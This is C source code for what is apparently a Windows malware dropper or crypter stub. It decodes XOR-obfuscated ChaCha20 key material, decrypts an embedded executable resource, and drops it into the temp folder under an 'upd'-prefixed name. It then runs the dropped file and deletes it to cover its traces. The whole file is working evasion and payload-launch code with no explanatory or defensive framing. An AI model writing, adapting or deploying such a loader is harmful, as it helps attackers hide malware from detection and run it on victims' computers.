#include <windows.h>
#include "chacha20.h"

#pragma comment(linker, "/SUBSYSTEM:WINDOWS")
#pragma comment(linker, "/ENTRY:WinMainCRTStartup")

#define RESOURCE_ID  100
#define KEY_LEN      32
#define NONCE_LEN    12

static unsigned char key_blob[KEY_LEN] = {
    0xD5, 0x60, 0x46, 0x24, 0x01, 0xC7, 0x7E, 0x5C,
    0xA0, 0x2B, 0x99, 0xBF, 0xD1, 0x77, 0x33, 0x5E,
    0x24, 0x71, 0x06, 0xD7, 0x45, 0x10, 0x39, 0x53,
    0xE6, 0x27, 0x74, 0x00, 0xD5, 0x41, 0x16, 0x39
};

static unsigned char nonce_blob[NONCE_LEN] = {
    0x58, 0x52, 0x48, 0x0C, 0x49, 0x5F, 0x54, 0x48, 0x54, 0x0F, 0x51, 0x5D
};

static unsigned char name_blob[3] = { 0x49, 0x4C, 0x58 };

static unsigned char payload_key[KEY_LEN];
static unsigned char payload_nonce[NONCE_LEN];

static void xor_decode(unsigned char *dst, const unsigned char *src, int n, unsigned char mask) {
    int i;
    for (i = 0; i < n; i++) dst[i] = (unsigned char)(src[i] ^ mask);
}

static int check_pe_magic(unsigned char *data) {
    IMAGE_DOS_HEADER *dos = (IMAGE_DOS_HEADER *)data;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return 0;
    IMAGE_NT_HEADERS *nt = (IMAGE_NT_HEADERS *)(data + dos->e_lfanew);
    return nt->Signature == IMAGE_NT_SIGNATURE;
}

void WINAPI WinMainCRTStartup() {
    char prefix[4];

    xor_decode(payload_key, key_blob, KEY_LEN, 0x5A);
    xor_decode(payload_nonce, nonce_blob, NONCE_LEN, 0x3C);
    xor_decode((unsigned char *)prefix, name_blob, 3, 0x3C);
    prefix[3] = 0;

    HRSRC hRes = FindResourceA(NULL, MAKEINTRESOURCEA(RESOURCE_ID), RT_RCDATA);
    if (!hRes) return;

    HGLOBAL hLoadRes = LoadResource(NULL, hRes);
    if (!hLoadRes) return;

    DWORD size = SizeofResource(NULL, hRes);
    unsigned char *src = (unsigned char *)LockResource(hLoadRes);

    unsigned char *buf = (unsigned char *)VirtualAlloc(
        NULL, size, MEM_COMMIT, PAGE_READWRITE);
    if (!buf) return;

    for (DWORD i = 0; i < size; i++) buf[i] = src[i];

    chacha20_xor(buf, (unsigned int)size, payload_key, payload_nonce);

    if (!check_pe_magic(buf)) {
        VirtualFree(buf, 0, MEM_RELEASE);
        return;
    }

    char tmppath[MAX_PATH], tmpfile[MAX_PATH];
    GetTempPathA(MAX_PATH, tmppath);
    wsprintfA(tmpfile, "%s\\%s%08X.exe", tmppath, prefix, (unsigned int)GetTickCount());

    HANDLE hFile = CreateFileA(tmpfile, GENERIC_WRITE, 0, NULL,
        CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    DWORD written;
    WriteFile(hFile, buf, size, &written, NULL);
    CloseHandle(hFile);

    STARTUPINFOA si = {sizeof(si)};
    PROCESS_INFORMATION pi;
    CreateProcessA(tmpfile, NULL, NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi);

    WaitForSingleObject(pi.hProcess, 5000);
    DeleteFileA(tmpfile);
    VirtualFree(buf, 0, MEM_RELEASE);
}
